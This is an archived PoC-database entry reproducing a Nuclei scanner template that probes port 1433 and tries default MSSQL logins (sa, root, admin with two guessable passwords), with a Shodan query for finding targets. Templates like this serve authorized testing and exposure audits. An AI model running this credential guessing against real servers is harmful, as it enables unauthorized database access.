---
title: 'mssql-default-logins: Microsoft Sql - Default Logins'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: Microsoft Sql
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/mssql-default-logins.yaml
biupoc_url: https://poc.biu.life/ti/SRI1gTEF2eNUnAFXOPZXT0B4RdHmfJeeX3BP1eSL6hL-CG3UCpZEpYptM7cyGB9irh19Lvjd2FC41eCvSraRDWkUUEg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mssql-default-logins.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9342
- https://www.sqlservercentral.com/forums/topic/sql-server-default-username-and-password
- https://learn.microsoft.com/en-us/sql/relational-databases/security/choose-an-authentication-mode?view=sql-server-ver17
- https://stackoverflow.com/questions/3430759/what-is-the-default-username-and-password-of-my-sql-server-express
- https://github.com/gauravnarwani97/MsSQL-default-credentials
- https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/logging-in-to-sql-server?view=sql-server-ver17
---

# mssql-default-logins: Microsoft Sql - Default Logins

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SRI1gTEF2eNUnAFXOPZXT0B4RdHmfJeeX3BP1eSL6hL-CG3UCpZEpYptM7cyGB9irh19Lvjd2FC41eCvSraRDWkUUEg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Microsoft Sql
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A MSSQL service was accessed with easily guessed credentials.

## PoC

```yaml
id: mssql-default-logins

info:
  name: Microsoft Sql - Default Logins
  author: Ice3man543,tarunKoyalwar
  severity: high
  description: |
    A MSSQL service was accessed with easily guessed credentials.
  metadata:
    max-request: 7
    shodan-query: port:1433
  tags: js,mssql,default-login,network,vuln

javascript:
  - pre-condition: |
      var m = require("nuclei/mssql");
      var c = m.MSSQLClient();
      c.IsMssql(Host, Port);
    code: |
      var m = require("nuclei/mssql");
      var c = m.MSSQLClient();
      c.Connect(Host,Port,User,Pass)
    args:
      Host: "{{Host}}"
      Port: "1433"
      User: "{{usernames}}"
      Pass: "{{passwords}}"
    payloads:
      usernames:
        - sa
        - root
        - admin
      passwords:
        - SqlServer0
        - SqlServer2021
    attack: clusterbomb
    matchers:
      - type: dsl
        dsl:
          - "response == true"
          - "success == true"
        condition: and
# digest: 4a0a00473045022100dd423f927dcc190332a53bc95c8700d803e57eddea58120543cc6cd470b4926202206d20e4a68b1a2f94a84a41e3343640c75df5484c49327cf0ce6daae5c489c873:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mssql-default-logins-microsoft-sql-default-logins.yaml`](../../pocs/2025/2025_mssql-default-logins-microsoft-sql-default-logins.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/mssql-default-logins.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mssql-default-logins.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9342
- https://www.sqlservercentral.com/forums/topic/sql-server-default-username-and-password
- https://learn.microsoft.com/en-us/sql/relational-databases/security/choose-an-authentication-mode?view=sql-server-ver17
- https://stackoverflow.com/questions/3430759/what-is-the-default-username-and-password-of-my-sql-server-express
- https://github.com/gauravnarwani97/MsSQL-default-credentials
- https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/logging-in-to-sql-server?view=sql-server-ver17
